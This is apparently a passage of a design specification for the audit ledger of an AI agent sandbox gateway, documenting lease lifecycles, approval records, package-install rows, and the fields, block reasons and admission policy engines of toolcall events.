`revoked`: every lease id the revoke reached. A lease of the turn that froze
an export (`export`), and the leases between it and the turn's, stay ACTIVE for
the push in a later turn, which needs its writer and the writer's ancestors
ACTIVE; `kept` names them, and is absent when nothing was kept. An approved lease a
ReadOnly turn set aside (§3.12 `carried`) stays set aside through further
ReadOnly turns, and ends with the next turn that neither carries it nor is
ReadOnly, a failed classification or a tainted session included
(`next_turn`), or when `GAS_APPROVAL_CARRY_S` runs out (`reason`
`carry_expired`, `next_turn` null); the session's end revokes it. A subagent's
lease is never kept, and the session's end revokes what was. A turn re-minted
within itself (narrowed for taint, released by an approver) is not an end; `axis.taint` and
`axis.approval.decided` record those. Nor is a turn that keeps the previous
turn's pending or approved lease (`axis.approval.carried`, §3.12), or one
that asks for the same authority (`axis.turn_lease_kept`, below): its lease
ends with the next turn that does not. An approver's stop revokes the whole
work and is recorded by `axis.approval.stop`.

```json
{
  "event": "axis.turn_end",
  "lease_id": "L104",
  "turn_end": { "turn": 0, "lease_id": "L104", "reason": "next_turn", "next_turn": 1,
                "revoked": ["L104", "L105", "L106"] }
}
```

With `GAS_TURN_LEASE=authority` (the default), a lease lasts as long as its
authority, not one turn. A new turn that asks for exactly what the current
turn's lease was minted under keeps that lease, and with it what the work
built in its directory: a virtual environment the registry hop installed,
which sync-back never brings to the host (`axis.registry_call`). The same
authority is the same envelope, category, approval and egress after the
taint and plan-first caps, the same catalog decision for the turn's own row
(its label, action, envelope, egress and AXIS capabilities), and the same
taint. Its siblings are kept row by row: each row the new turn asks for with
the same grant keeps its sibling, the others are set aside as at a turn's
end. The lease must be ACTIVE and unexpired, and still fit what is in force
(§17). A lease
that was held, approved, re-minted within its turn or minted for a plan is
never kept this way; nor is one after a classifier that failed, nor one
whose seed was refused (§3.9, `workspace_not_seeded`), so the next turn
seeds a new lease. Kept turns write no `axis.turn_end` and no sync-back
between them: the host's copy lags until a pull, an export or a turn with
other authority, and background processes live on across them. A turn that
asks for more or for less ends the turn. A lease it set aside is kept in the
same way by a later turn with its authority: after the current turn's
`axis.turn_end`, that turn acts on it again, and the work's head moves to it.
`axis.turn_lease_kept`, on the new turn's trace and the kept lease's lineage,
records either. `kept`
carries `turn` (the new turn), `from_turn` (the turn that minted the lease),
`lease_id`, its `envelope` and `category`, `catalog` (the new turn's
siblings), `aside` (those set aside) and `revoked` (those that ended), the
last two absent when empty, and for a lease taken back, whose turn before
named them in its `axis.turn_end`. `GAS_TURN_LEASE=turn` mints a lease for every
turn, and ends every sibling with its turn.

```json
{
  "event": "axis.turn_lease_kept",
  "lease_id": "L104",
  "kept": { "turn": 1, "from_turn": 0, "lease_id": "L104", "envelope": "ExecuteLocal",
            "category": "Testing", "catalog": ["L105"] }
}
```

### 3.17 `axis.model_auth_denied` (unified gateway, `GATEWAY_MODEL_AUTH=token`)

A model call is what moves a turn: on a new user prompt the gateway classifies
it, revokes the previous turn's leases and mints the next, unless the new turn
asks for the authority the current lease was minted under (§3.16). With
`GATEWAY_MODEL_AUTH=token` (production, and every subagent's session) a model
call must carry the session's token (`GATEWAY_MCP_TOKEN`, the one `/mcp`
requires) as `Authorization: Bearer` or `x-api-key`; the gateway takes both
headers off before the request goes upstream. A call without it gets 401 and
this row, written before the inference plane reads the call, so no turn
starts, ends or changes and no session start or lease is created for it.
The one exception is a bare `HEAD /`, which Claude Code sends without
credentials to check that its endpoint is reachable: the gateway answers it
itself, without forwarding it upstream and without a row.

`model_auth` carries `at` (when the call was refused), `reason` (`missing`:
no credential; `mismatch`: one that is not this session's), `method`, `path`,
`credential_digest` (the first 16 hex of the SHA-256 of the credential sent,
so another session's token is recognisable by its digest; never the
credential), `client` (the user agent, clipped), `turn` and `turn_lease_id`
(the turn that stayed current), and `suppressed`. Any process on the machine
can send such calls, so the first is written at once and then at most one row
per 10 s per session; `suppressed` counts the refusals before a row that were
not written, and session end writes the last one pending. Rows plus their
`suppressed` add up to every refusal. The §10 lineage fields are the
session's at the refusal, also on a row written later; none until the session
has a lease.

```json
{
  "event": "axis.model_auth_denied",
  "lease_id": "L104",
  "model_auth": { "at": 1793271868.214, "reason": "mismatch", "method": "POST", "path": "/v1/messages",
                  "credential_digest": "sha256:5d41402abc4b2a76", "client": "claude-cli/2.1.283",
                  "turn": 0, "turn_lease_id": "L104", "suppressed": 0 }
}
```

### 3.18 `axis.plan` (unified gateway, `GAS_PLANNING=on`)

One row per plan submitted (`gateway/planning.js`), through the gateway's
`submit_plan` or a harness's own plan approval (Claude Code's `ExitPlanMode`
through `permission`). `plan` carries `plan_digest` (`sha256:` of the text,
which is kept beside the ledger as `<GAS_PLANS_DIR>/<hex>.md`), `bytes`,
`turn`, `lease_id` (the lease acting when it came), `needs` (`ExecuteLocal` \|
`WriteCapable`: what the plan said, or what the user's request was classified
as, `ExecuteLocal` at least) and `via` (`submit_plan` \| `ExitPlanMode`). What
came of it is the plan's `axis.approval.decided` row (§3.19). Carries the §10
lineage fields of the lease acting when the row was written. Never the text.

### 3.19 `axis.approval.*` for plans and questions

A plan, a question, or the registry hop's amber (§3.10) goes to GAS's approver
as a held turn does, and is recorded the same way: `axis.approval.pending` when it is sent,
`axis.approval.decided` when the approver answers or it expires. `approval`
carries `approval_id`, `kind`, `turn`, `requested_at`, and:

| `kind` | pending | decided |
|--------|---------|---------|
| `plan` | `plan_digest`, `needs`, `via`, `held_lease_id` (the turn's lease when it came), `taint` | `decision`, `outcome` (`approved`, `denied`, `expired`, `unavailable`, `stale` when the turn or its lease had changed, or the session's taint had a newer `generation` than the one the approver was shown, `mint_failed`), `approver`, `reason`, `latency_ms`, `plan_digest`, and when approved the execution lease's `lease_id` and `envelope` |
| `question` | `via` (`ask_user` \| `AskUserQuestion`), `question_digest`, `options` (how many) | `decision` (`answered`, `denied`, `expired`, `unavailable`), `approver`, `reason`, `answer_digest`, `latency_ms` |
| `packages` | `registry` (the catalog row's slot), `stage` (`names`, `consult`, `resolved`, `quarantine`, and for npm `scripts`), `packages` (each `name`, `class`, `why`, `required_by`), `taint` | `stage`, `decision` (`approved`, `denied`, `expired`, `unavailable`), `approver`, `reason`, `latency_ms` |

An approved plan's lease row has the plan's digest (`leases.plan_digest`,
inherited by the turn's catalog children), and every call under it cites it
(§4 `admission.evidence` `plan`). A plan with no approver to reach gets no
approval rows, only its `axis.plan` row, and so does a plan for a turn
DefenseClaw vetoed, which cannot be approved. Never the plan, the question or
the answer; the approver's own log keeps the same digests.

### 3.10 `axis.registry_call` (unified gateway, `GAS_REGISTRY_HOP=on`)

One `install_packages` call (`gateway/registry_tool.js`,
`shared/registry/hop.js`) writes a row with `stage` `receipt` before anything
is fetched, and one with `stage` `done` whatever came of it. `registry`
carries `stage`, `lease_id` (the lease of the turn whose registry claim it
fetched under: the least privileged that holds one), `route` (as on
`axis.fetch`, §3.9.1), `turn_lease_id` (the turn's own lease, where it
delivered and installed), and:

- `receipt`: `receipt` (its id), `kind` (`names` \| `lockfile`), `resolved`,
  `installer`, `environment`.
- `done`: `registry` (the catalog row's slot), `scope` (`full` \| `lockfile`,
  the claim as a tainted session narrows it), `tainted`, `kind`,
  `lockfile` (its path in the repository, for a lockfile),
  `environment`, `requested` (the names and versions asked for, or the
  lockfile's pins), `approvals` (per `stage`: how many items, `decision`,
  `approver`), `consult` (`verdict` `admit` \| `hold` \| `refuse`, `engine`,
  `reason`, `rule_ids`), `resolved` (each `name`, `version`, `file`,
  `sha256`, `class` `green` \| `amber`, `why`, `required_by`), `receipt`,
  `delivered` (each `name`, `version`, `filename`, `sha256`), `installed`
  (each `name`, `version`, `sha256`, as pip's report in the sandbox gives
  them), `installer` (pip's `name`, `version`, `file`, `sha256`), `decision`
  (`installed` \| `refused` \| `install_failed` \| `installed_unexpected` \|
  `installed_incomplete`, when pip's report leaves out a delivered package \|
  `failed`), `reason` (the refusal's code, such as `tainted_name_request`,
  `not_approved`, `consult_refused`, `hash_mismatch`, `host_not_named`,
  `no_pin`, `no_registry_lease`, `name_a_row` (two leases hold a claim for
  the ecosystem and neither is below the other; the call names one with
  `authority`), `unknown_row`, `ambiguous_row`, `row_not_held` (as on
  `axis.fetch`), `read_only_turn`, `restore_needs_approval`,
  `restore_file_gone`, `restore_changed`, `restore_unpinned`, `lease_revoked`
  when the registry lease or the turn's, or any lease above either, was
  revoked or past its expiry at the receipt, the drop, or, for npm, before
  the fetch after the last approval or the delivery into the turn's inbox) and
  `message`.
- For an npm row (`shared/registry/npm_hop.js`), the `done` row has
  `ecosystem` `npm`, `kind` `lockfile`, `into` (the `node_modules` it
  installed), `environment` null and `resolved` empty, and in their place
  `npm`: `packages` (tarballs planned), `skipped`, `pinned_by_lockfile`,
  `pinned_by_index` (each `name@version` pinned to the index's sha512),
  `amber`, `scripts` (`allowed`, `approved`, `off`), `prebuilt` (each
  binary of the row's `prebuilt` delivered for an install script: `name`,
  `version`, `file`, `sha256`), `lockfile_sha256`,
  `pinned_sha256` (the copy `npm ci` read), `pinned_changed`, `metadata`
  (each document URL the host fetched for npm) and `rounds`; `delivered` is
  `tarballs`, `node` and, when any, `prebuilt` (how many), `installed` is `installed` and `unexpected`, and
  `installer` is Node's `name`, `version`, `filename`, `sha256`. Its reasons
  include `lockfile_hash_missing`, `lockfile_credentialed_registry`,
  `lockfile_url_host`, `lockfile_git`, `lockfile_not_enough`,
  `tainted_index_pin` and `installer_platform`; its receipt carries `npm`,
  `installer` and `into`. An npm install by name has `kind` `names`,
  `requested` (each `name@range` the model asked for), `into`
  `node_modules`, and in `npm` also `top` (each requested package's
  `name@version`, as npm resolved it), `documents` (metadata documents
  fetched), `resolve_rounds` and `files` (each `path` of the lockfile the
  host built, its `version`, `sha512`, and `inBundle`, `optional`, `dev`,
  `peer` when set: what a rebuild takes, exactly, with no resolve);
  `pinned_by_lockfile` is 0 and `pinned_by_index` lists every package. Its
  reasons also include `resolve_failed`, `resolve_unverified` (npm chose
  what no document the host fetched publishes, a version outside the range
  that asks for it, or a package the request does not reach),
  `resolve_too_large`,
  `index_hash_missing`, and for a rebuild `restore_unpinned`,
  `restore_changed` and `restore_file_gone`; its
  receipt, recorded before any tarball and after the metadata documents
  only, carries `kind` `names`, `requested`, `installer` and `into`.

A rebuild writes the same rows with `restore: true` on both. Sync-back never
brings a `.venv` to the host, so when a turn's lease comes into the sandbox
from the host's copy (a new lease, a sandbox closed idle, the first turn of a
resumed session), the gateway runs the work's earlier installs again into it
before that lease's first call, unless `GAS_REGISTRY_RESTORE=off`: this
session's, and the `done` rows that installed in the work's earlier sessions,
which the gateway reads once a session from the ledger while the work's root
is `ACTIVE` (through the broker, `registry.history`). Each asks for the names
the model asked for, pinned to the versions installed, and takes exactly the
files that row's `resolved` names, by version and sha256; or the same
lockfile; under the leases the turn holds now, with every check again. An
index that no longer serves one of those files for the sandbox is refused as
`restore_file_gone`, a set that resolves to other packages, or an npm
install whose catalog now gives other prebuilt binaries than its `prebuilt`
names, as `restore_changed`, and a row whose `resolved` does not name each file as
`restore_unpinned`; nothing is installed. Nobody is asked:
what needs the approver takes the work's earlier approval of exactly that
request (an `axis.approval.decided` `approved` for a packages request of the
same `registry`, `stage` and packages, §3.12), recorded as
`axis.approval.carried`, and the `done` row's `approvals` name that approver;
without one it is refused as `restore_needs_approval`. A turn that cannot
install (no registry claim, or `ReadOnly`) gets no rebuild and no row.

The install itself is an ordinary `run` under the turn's lease, with its own
`axis.toolcall` row. Carries the §10 lineage fields of the session's lease.
Names, versions and sha256s; never a file.

### 3.10.1 `axis.service_open`, `axis.service_traffic`, `axis.service_close` (unified gateway, `GAS_SERVICE_PORTS=on`)

One service `open_service` opened (`gateway/service_tool.js`). Each row's
`service` carries `service_id` and `lease_id` (the turn's lease it runs
from), and:

- `axis.service_open`, once it listens and its port is open, before the
  owner is given the link: `lease_epoch`, `command_redacted`, `env_keys`
  (names only), `service_sha256` (the digest the broker's receipt is for,
  `axis.service.intent`), `command_id` (that receipt), `approval_id` and
  `approver` (its `axis.approval.decided`, `kind` `service`),
  `policy_digest`, `uid` (the service's, in the sandbox), `host_port` and
  `owner_uid`. The `service` record includes the mode pair, start counts and
  `wall_ms`; readiness attests invocation, not enforcement (`axis_enforced`
  null). Only `per_call` supports services. A service whose open the ledger
  does not take is stopped.
- `axis.service_traffic`, at most once a minute while its counts change,
  and once more as it closes (`last: true`): `requests` (forwarded),
  `refused` (no token, another Host, an upgrade, too large), `failed` (the
  service did not answer, or an answer passed the limit), `bytes_in`,
  `bytes_out` and `status` (by class, `2xx`, `4xx`, ...). Counts since it
  opened.
- `axis.service_close`: `reason` (`closed`, `lease_ended`: no longer live
  at the epoch it opened under, under a withdrawn catalog row, or holding work
  from a lease that was stopped (§12), `lease_released:<why>`: its lease left the sandbox, as at a turn's
  end, or was set aside for a later turn (`set_aside`, §3.16), `tainted`, `idle`, `gateway_closing`),
  `stopped` (the helper stopped it), `opened_at`, `duration_s` and the
  counts.

Its approval is `axis.approval.pending` and `axis.approval.decided` with
`kind` `service`, `service_id`, `lease_id`, `command` (redacted) and
`env_keys` (§3.12). Never the link, its token, a path, a header or a body.

---

## 4. Field reference — `axis.toolcall`

### `command`
| Field | Type | Description |
|-------|------|-------------|
| `seq` | integer | 0-based, monotonic per session |
| `argv_redacted` | string[] | the executed argv with recognised secrets masked as `<redacted>`. For one of the gateway's file tools, the tool and its arguments instead, with each content as its digest and size, e.g. `["write", "src/app.py", "content sha256:… 812 bytes"]` |

`attributes."tool.name"` is `run`, or the file tool's name (`read`, `write`,
`edit`, `glob`, `grep`).

### `route`

How a `run` or file call came to its lease (`shared/run_authority.js`
`routeOfResolved`).

| Value | Meaning |
|-------|---------|
| `{ "by": "turn" }` | It named no row, or the session has no catalog: the turn's own lease |
| `{ "by": "named", "reason": "catalog_allow" \| "turn_row" }` | It named a row the turn holds, by `role_id` or exact label: that row's lease, or the turn's own for the turn's row |
| `{ "by": "fallback", "reason": … }` | It named a row it could not act as; `reason` is the `axis.lineage.authority_mismatch` reason, and the call ran on the turn's lease |

### `output`

Present when the call ran under another row's lease than the turn's own
(`route` `named` with `catalog_allow`, or `routed`): whether its output went
back to the model (`shared/output_flow.js`). The conversation is the turn's,
and the other rows of the turn act on it too, so another row's output comes
back only when it carries nothing the turn's own lease could not read. With
`GAS_LEDGER_CONTENT=on` the output is in `content` either way, and goes to the
trace receiver: that is the record, which nothing reads back into a session.

| Value | Meaning |
|-------|---------|
| `{ "to_model": "shown", "by": "read_scope" }` | The row's lease reads nothing the turn's lease cannot (its AXIS policy's read-only and read-write paths, a read-only workspace counted as read, each within one of the turn's; the turn's denies all among its own), apart from paths of its AXIS capabilities that `axis-capabilities.yaml` marks `public: true`, and its network is blocked. A row's `project` does not count: every lease of a work is seeded from the same head, and a `local` row's copy holds only that, what a `publish` row committed, and what it wrote itself. Nor does its egress: the sandbox's network is blocked, and the gateway's routes that carry a row's egress (WebFetch, WebSearch, the push hop) write nothing into a lease; their own results are `outside` (§6.6). The model gets the output, as from the turn's own lease |
| `{ "to_model": "hidden", "reason": … }` | The model gets exit, duration and the digests of stdout and stderr, and a fixed line saying which row would show it. `reason`: `reads_more`, `network`, or `policy_unverified` (either lease's policy did not verify or parse) |

Only the **redacted** argv is persisted — the raw command is never written to the
audit DB. AXIS performs no command-string inspection, so `redactCommand()`
(masking known key shapes: `AKIA…`, `ghp_…`, `sk-ant-…`, `sk-…`, `xox[b-s]-…`;
`--password/--token/--secret/--api-key` / `*_TOKEN=`/`*_SECRET=`/`*_KEY=`
values; credential headers such as `Authorization:`, `Proxy-Authorization:` and
`X-Api-Key:`; `-u`/`--user`/`--proxy-user` values; and `user:pass@` in URLs) is
the only guard preventing an inline secret from landing in the store.

### `decision`

`axis.toolcall.decision` is **whether execution was admitted**. It is not the policy object
(`admission.decision`) and not the inference-plane HTTP disposition.

**Compatibility:** Earlier schema 1.2 documentation described `allow` as
proof that AXIS ran. Use `axis_invoked` for a new invocation and `axis_enforced`
for enforcement instead. Schema 1.2 rows may lack these fields or the start
counts. Missing or null evidence means unknown, not `false` or zero.

| Value | Meaning |
|-------|---------|
| `allow` | Admitted (see `outcome` and `axis_invoked` for what happened). `block_reason` is **`null`**. |
| `block` | Refused **before** execution. Always `outcome=not_run`. Why: see `block_reason`. |

Never emit `deny`. Never emit `decision=error` (the 1.1 mixed field) — a non-zero
exit after admit is `allow` + `outcome=command_error` (or `sandbox_error` /
`timeout`).

### `outcome`

What happened **after** admission.

| Value | Meaning |
|-------|---------|
| `ok` | Exit 0 |
| `command_error` | Non-zero exit with no AXIS denial stamp (failed pytest **or** current-AXIS contain) |
| `sandbox_error` | Non-zero **and** an AXIS-stamped denial line in the per-call wrapper streams |
| `timeout` | Command timed out |
| `not_run` | Execution refused (`decision=block`) |

### `block_reason`

`null` on `allow`. Required on `block`:

| Value | Meaning |
|-------|---------|
| `policy` | Pre-exec admission refused (`admission.decision=refuse` or `require_approval`): the policy engines (`admission.engine`), or the synthetic path `AXIS_ADMISSION_REFUSE=1`. |
| `audit_unavailable` | `AUDIT_REQUIRED=1` and the SQLite sink is down, or has lost an event since the connector started. Dominates policy. `admission.decision` stays `admit`. |
| `ledger_state_mismatch` | The lease row this call would act on (or its parent) disagrees with the authority log (§17): edited, injected or rewound outside the broker. `admission.decision` stays `admit`, `admission.reason=ledger_state_mismatch`; an `axis.ledger.state_mismatch` event names the row and field. |
| `guard_unavailable` | A policy engine gave no verdict and none refused (`admission.engine.reachable=false`). `admission.decision` stays `admit`, `admission.reason=guard_unavailable`. |
| `rules_mismatch` | The broker runs `GAS_PROFILE=production` and the gateway judged the call by admission rules other than the file the broker's `ADMISSION_RULES` names (`admission.authority.rules.match=false`). A deployment out of step, not a policy verdict: `admission.decision` stays `admit`, `admission.reason=rules_mismatch`. Outside production the call runs and the mismatch is only recorded. |
| `workspace_not_seeded` | The turn's lease was not given the work's latest files (`axis.workspace_seed` §3.9 says why: `source_not_synced`, `source_lost`, `source_busy` or `copy_failed`; with `GAS_TURN_STAGING=on`, also `staging_not_brought_up`, §3.9.6), so no call runs on it. `admission.decision` stays `admit`, `admission.reason=workspace_not_seeded`. AXIS never ran. |
| `principal_mismatch` | The presented lease is another account's work (§3.3.3): its owner the kernel named as another uid than the session acts as, or (a session the kernel named) an asserted owner of another name. Recorded as `axis.lineage.principal_mismatch`. |
| `lease_revoked` | The lease, or any lease above it, is no longer `ACTIVE` (DRAINING or REVOKED). Never used for store-down. |
| `dependency_not_active` | The lease is `ACTIVE`, but it holds work it received from a lease that was stopped, or whose catalog row was withdrawn, also after that lease ended normally (§12, dependencies): a staging bring-up, a seed or carry, or a subagent's delivered changes. `admission.decision=refuse`, `admission.reason=dependency_not_active`. The refusal names the stopped lease: `dependency` on the `axis.toolcall` row, and in what the agent is told. AXIS never ran, and nothing runs on the lease again. |
| `dependency_limit` | The lease is `ACTIVE` and no lease whose work it holds was found stopped, but that work reaches more than 1024 leases (§12, dependencies), more than a check walks. `admission.decision=refuse`, `admission.reason=dependency_limit`, and no `dependency`. New work (`AXIS_NEW_WORK`) starts without them. AXIS never ran. |
| `authority_changed` | The lease, or one above it, no longer fits what is in force (§17, lease stamp): its catalog row was removed or narrowed, now needs an approval it was not minted on, or an outside tool is offered that the turn's lease was not granted with. The writer revoked it (`axis.authority.changed`). The gateway admits again only what no longer fits, under what is in force now, which may ask for approval, and runs the call again once. Leases that still fit carry on. |
| `row_withdrawn` | The lease, or one above it, is stamped with a catalog row an approver withdrew after it was minted (`axis.row.withdrawn`). Terminal: unlike `authority_changed`, nothing is admitted again and the model is told not to retry; neither a restore nor a new catalog brings the lease back. `admission.withdrawal` names `label`, `withdrawal_id`, `withdrawn_lease_id` and `withdrawn_at`. |
| `unknown_lease` | Presented lease id is not in STATE. Not a mint. Never upsert. `lease_id` on the refused toolcall is that presented id. `campaign_id` is **NULL** (no derived root). Not `campaign_mismatch`. |
| `stale_epoch` | G2 fencing: last-granted `expected_epoch` ≠ this node's ledger epoch. Parent revoke is `lease_revoked`, not this. |
| `cross_lease_state` | Gateway-mediated undeclared share (audience outside the writer's lease cone). Landlock making a path unopenable is **not** this — that stays `allow` + `command_error` / `sandbox_error`. |
| `egress_refused` | Git-push hop not eligible (parse, audience, WriteCapable, dest, approver, named export). AXIS never ran. `AXIS_APPROVER` is **not** grant approval. |
| `publish_mismatch` | Grant path: argv dest, frozen manifest, writer vs Publish lease, or SHA does not match. Durable; never a silent deny. The row's `publish_mismatch` names the check: `argv_dest`, `multi_writer` (exports from more than one lease since the last push that landed on this repo), `bad_manifest`, `writer_is_publisher`, `frozen_changed`, `grant_mismatch` or `dest_not_file`; see [`publish_mismatch`](#publish_mismatch-git-push). |
| `publish_content` | The publish scan found what looks like a credential or a secret file in the bytes to be published: at export, nothing is frozen and no export row is written; at `git push`, no fetch, no grant, no push. `publish_scan` says where. `admission.decision=refuse`. AXIS never ran. |
| `export_escape` | Pack walk would have left the lease (`..`, absolute, mount `EXDEV`). AXIS never ran. |
| `export_symlink` | Freeze: a named export path is a symlink or crosses a recorded pack skip. The packer skips links and does not fail the archive. AXIS never ran. |
| `export_too_many` | Pack walk hit the export entry cap. AXIS never ran. |
| `export_needs_development` | An `export <files>` from a lease that may not export: one that can push (GitHub egress, the Publish row) or only reads. Only a lease that writes and cannot push exports, so the request belongs in a Development turn of its own; approving this turn would not let it. A turn held for an approver whose approved lease could export is not refused this way: its held lease's export stays `egress_refused` ("this lease cannot export"), and the refusal tells the model to wait for the decision. Nothing is packed or frozen. AXIS never ran. |
| `receipt_unbound` | A native Bash call (`GAS_NATIVE_FILE_TOOLS=staged`, §6.11) whose admission came back without a receipt bound to its `tool_use_id` and argv (no ledger, or a broker that does not bind). AXIS never ran. |

Precedence: `audit_unavailable` > `ledger_state_mismatch` > `guard_unavailable` >
`lease_revoked` > `dependency_not_active` > `dependency_limit` > `cross_lease_state` > `workspace_not_seeded` > `require_approval` > `policy`.

**Fallback sink.** A `block_reason=audit_unavailable` event cannot be written to
the SQLite file that just failed. Producers also append to `AUDIT_FALLBACK`
(default `$AUDIT_DB.fallback.jsonl`) and emit a stderr line containing
`AUDIT_UNAVAILABLE`. That path must not use `better-sqlite3`.

**Gateway log.** The gateway's and the stdio connector's own log lines are
for operators debugging the gateway, not events: they go to stderr and to
`$AUDIT_DB.log` (`GATEWAY_LOG`), stamped with the time and session and
redacted like `argv_redacted`. No lease can read the file. Nothing this
contract records is found only there.

**Joint invariant** (asserted in tests):

1. `allow` ⇒ `outcome ≠ not_run` ∧ `block_reason = null`
2. `block` ⇔ `outcome = not_run` ∧ `block_reason ≠ null`

### `admission.*` (schema 1.2, pre-exec)

Written **once, before execution**, by the admitting component — not inferred
from exit codes. Do not backfill `admit` onto 1.1 rows.

| Field | Values | Meaning |
|-------|--------|---------|
| `admission.decision` | `admit` \| `refuse` \| `require_approval` | Policy/authority object. Never `deny`. |
| `admission.reason` | string \| null | Why. `policy` / `require_approval` / `lease_revoked` / `cross_lease_state` / infra notes. Reserved (not emitted): `skill_unsigned`, `skill_quarantined`, `skill_tombstoned`. |
| `admission.policy_digest` | string \| null | Digest the verdict was keyed on. Null on admit. D4 refuse stamps the SHA-256 of `cisco-verdict.replay.json`; an admission-engine refusal stamps the digest of the rules it judged by, or, with both engines, `admission.engine.policy_digest`. |
| `admission.approver` | string \| null | Reserved; enum + test fixture, not a human UI. |
| `admission.evidence` | array | `{kind, digest}` citations the gate used, on **admit and refuse**, with `reason` (at most 64 characters) where a citation needs one. Filled today when the source exists: `policy` (pin / `policy_digest`), `envelope`, `chokepoint`, `harness`, and `ingress` once per tool result that tainted the session (its `llm.ingress` digest, newest 16; §6.6). `memory` is on **every** admission: the project memory in force (`shared/harness_launch.js` `memoryEvidence`), the `sha256:` of the exact text passed in the system prompt, which covers the files in load order (§3.1 `harness_launch.project_memory.sha256`); the digest of no bytes (`sha256:e3b0c442…b855`) with `reason` the memory's state (`off`, `absent`, `withheld`, `unscreened`, `refused`) when the launch passed none; `null` with `reason` `no_launch_record` (a launch that opened nothing, or a harness GAS did not launch) or `launch_record_unreadable` when there is no record to say. `plan`, on every admission under a lease an approved plan minted or its children (§3.9): the plan's `sha256:`, as on the lease row (`leases.plan_digest`); absent under any other lease. A row without a `memory` citation was written before the field existed. `skill` is on every admission of a launch that had `GAS_SKILLS=on`: the `sha256:` of GAS's skills list passed in the system prompt (§3.1 `harness_launch.skills.sha256`), or the digest of no bytes with `reason` the set's state when it passed none; absent otherwise (`shared/harness_launch.js` `skillsEvidence`). `developer_skill`, the same for the developer's own skills on every admission of a launch that had `GAS_DEVELOPER_SKILLS=on` (§3.1 `harness_launch.developer_skills.sha256`; `developerSkillsEvidence`). Unused until a skill store exists: `retrieve` \| `parent_skill` \| `attach` \| `base_model`. Filling a kind does not bump schema, and the kind list is open (`ingress`, `memory`, `plan`, `skill` and `developer_skill` are additive). Not ground truth. |
| `admission.engine` | object \| absent | The policy engines' record of the call, absent only with `GAS_POLICY_ENGINES=none`: `name` (the engine that judged, `defenseclaw` \| `amd-rules`, or `defenseclaw+amd-rules` when both did), `version`, `policy_digest` (the policy that judged, on every verdict, admit included; `admission.policy_digest` is set only on a refusal or hold), `mode` (`enforce`; `observe` on the Claude Code hook's record), `verdict` (`admit` \| `refuse` \| `require_approval`), `reason`, `reachable`, `severity`, `rule_ids`, `would_block` (whether enforcing the verdict stops the call), `latency_ms`, and `evaluation_id` when the engine names its evaluation (DefenseClaw does); `agent_identity_id` and `agent_instance_id` when it names the agent identity and session instance it derived for the call (DefenseClaw's `agt-…` and `ais-…`, on its hook route from 1.0.6; DefenseClaw's own ids, not GAS's `harness.agent_id` and `harness.conversation_id`). When both engines judged, `engines` holds each one's own block in the same shape (DefenseClaw's first), the top level is their combination (below), and `version` is null. Additive: no schema bump. |
| `admission.authority` | object \| absent | What the writer admitted the call under besides its policy (§17): `label` and `row` (the lease stamp's catalog row and that row's version at the mint; null for none), `catalog` (the digest of the catalog file in force, null without one), `admission_rules` (the writer's admission rules version, as in `axis.policy.changed`), and, when the gateway sent its own, `rules` `{gateway, writer, match}`. Absent on a call refused before admission. Additive: no schema bump. |

Operator filter (D2.2): `scripts/query_refusals.py` —
`admission.decision = 'refuse'` vs `outcome = 'command_error'`.

Containment during an already-admitted call stays `decision=allow` +
`outcome=command_error`.

**Policy engines.** `GAS_POLICY_ENGINES` names the engines that judge each
call before the broker commits it, and `admission.engine.name` records them
on every call. They check a call; the lease and the catalog grant it.
`defenseclaw` asks a DefenseClaw gateway, on its Claude Code PreToolUse route;
its policy digest is `sha256:` and the content hash of DefenseClaw's running
configuration (`/health` `provenance.content_hash`), which pins the rule pack.
`amd` asks the AMD rules (`platforms/halo/admission-rules.yaml`,
`ADMISSION_RULES` to override), in process, and its digest is the rules
file's and the AXIS policy's. They judge a `run` call by its command and a
file tool call by the paths it touches (a `read` as `cat` of its file, `glob`
and `grep` by the directory they search), and read a `~` path in the AXIS
policy's deny list under the gateway's home, the session VM harness's and
each desk user's. The default, `defenseclaw,amd`, asks both at
once and enforces the stricter verdict: either engine's refusal refuses the
call, either's hold holds it, and the call is admitted only when both admit
it. An engine with no answer refuses the call (`guard_unavailable`) unless the
other refused it. The combined block's `rule_ids` are both engines', in
order; its `severity` is the higher; `evaluation_id`, `agent_identity_id`
and `agent_instance_id` are DefenseClaw's; and its `policy_digest` is the
SHA-256 of both engines' digests, null when either cannot name its policy. `none`, for tests, leaves the broker and AXIS as the
gates and records no `admission.engine`. Whatever the engines, the lease
checks and their precedence above are the connector's own.
`GAS_POLICY_AUTHORITY`, which named a single engine, stops the connector when
set. The optional Claude Code hook (§15) also asks DefenseClaw, and only logs.

### Lease policy and limits

| Field | Type | Description |
|-------|------|-------------|
| `envelope` | string \| omitted | The lease's envelope: `ReadOnly` \| `ExecuteLocal` \| `WriteCapable`. Omitted for a lease without one (root, legacy), which runs under ReadOnly. |
| `policy_digest` | `sha256:<hex>` \| omitted | The AXIS policy the call was given: its envelope's pinned policy, composed with the lease's AXIS capabilities when it has some. Omitted when no policy verified; the call is then refused (`outcome=sandbox_error`). |
| `policy_digest_reason` | string \| omitted | Set only when the call did not get the policy it was meant to, and says why: its turn's lease was minted ReadOnly because the policy of the envelope the turn was given did not verify (`envelope` is then `ReadOnly`), or its lease's own policy did not verify at the call. `policy_digest` is then ReadOnly's, or absent when even ReadOnly did not verify. `mismatch` (the policy does not match its pin), `skipped` (no pin), `unavailable`, `policy_missing`, `capabilities_invalid` (a capability the platform does not define, or a malformed capabilities file), `capabilities_<reason>` (the capabilities file fails its pin). |
| `limits` | object \| omitted | The lease limits the call was given, those of its policy's envelope in the pinned `lease-limits.yaml`, each lowered to any its lease's catalog row or a row above it sets (`limits`): `tasks`, `memory_mb` (no swap), `cpus`. Host AXIS applies them to the lease's cgroup; in the session sandbox the runner applies them to the call. A call they cannot be applied to is refused (`outcome=sandbox_error`) and never runs. Omitted where leases run without limits. |

### `publish_scan` (export and git push)

Set on an `export` or `git push` that was allowed, and on one the scan
refused. The scan (`shared/publish_scan.js`) reads the bytes to be published:
the writer's files at export, before they are frozen, and the verified frozen
copy before the push's grant is minted. It is deterministic and asks no model
or outside service.

| Field | Type | Description |
|-------|------|-------------|
| `publish_scan.version` | string | The rule set: `gas-publish-scan/1`. |
| `publish_scan.files` | integer | Files read, every byte of each. |
